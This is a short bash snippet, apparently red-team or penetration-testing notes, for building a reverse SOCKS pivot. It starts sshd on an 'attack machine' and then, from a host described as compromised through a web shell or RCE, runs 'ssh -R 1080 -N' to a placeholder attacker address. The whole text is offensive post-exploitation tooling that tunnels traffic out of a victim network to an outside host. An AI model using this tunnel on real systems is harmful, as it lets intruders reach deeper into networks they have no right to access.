#!/usr/bin/env bash
# On your attack machine, start an SSH server (if not already running)
sudo systemctl start sshd

# From the compromised host (via web shell, RCE, etc.):
ssh -R 1080 -N attacker@your-attack-ip
